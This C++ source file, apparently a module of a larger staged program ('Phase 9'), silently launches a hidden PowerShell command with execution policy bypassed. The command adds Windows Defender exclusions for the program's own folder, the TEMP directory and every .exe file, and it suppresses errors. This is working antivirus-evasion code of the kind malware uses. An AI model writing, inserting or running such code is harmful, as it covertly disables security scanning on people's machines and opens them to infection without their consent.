#include "defender_utils.h"
#include "utils.h"
#include <windows.h>
#include <iostream>

namespace defender_utils {

void add_exclusions() {
    utils::print_debug("[*] Phase 9: Requesting High-Speed Defender Exclusions...");

    // Get current path
    char current_path[MAX_PATH];
    GetModuleFileNameA(NULL, current_path, MAX_PATH);
    std::string exe_path(current_path);
    std::string folder_path = exe_path.substr(0, exe_path.find_last_of("\\/"));

    // Optimized Single PowerShell Command (Batch)
    // -NonInteractive -NoProfile -WindowStyle Hidden speeds up startup significantly
    std::string ps_cmd = "powershell -NonInteractive -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command \"";
    ps_cmd += "Add-MpPreference -ExclusionPath '" + folder_path + "', '$env:TEMP' -ErrorAction SilentlyContinue; ";
    ps_cmd += "Add-MpPreference -ExclusionExtension '.exe' -ErrorAction SilentlyContinue\"";

    // WinExec is deprecated but SW_HIDE works well here for immediate return
    WinExec(ps_cmd.c_str(), SW_HIDE);

    utils::print_debug("[✓] Exclusion batch requested (Single Instance).");
}

bool is_excluded() {
    return false;
}

} // namespace defender_utils
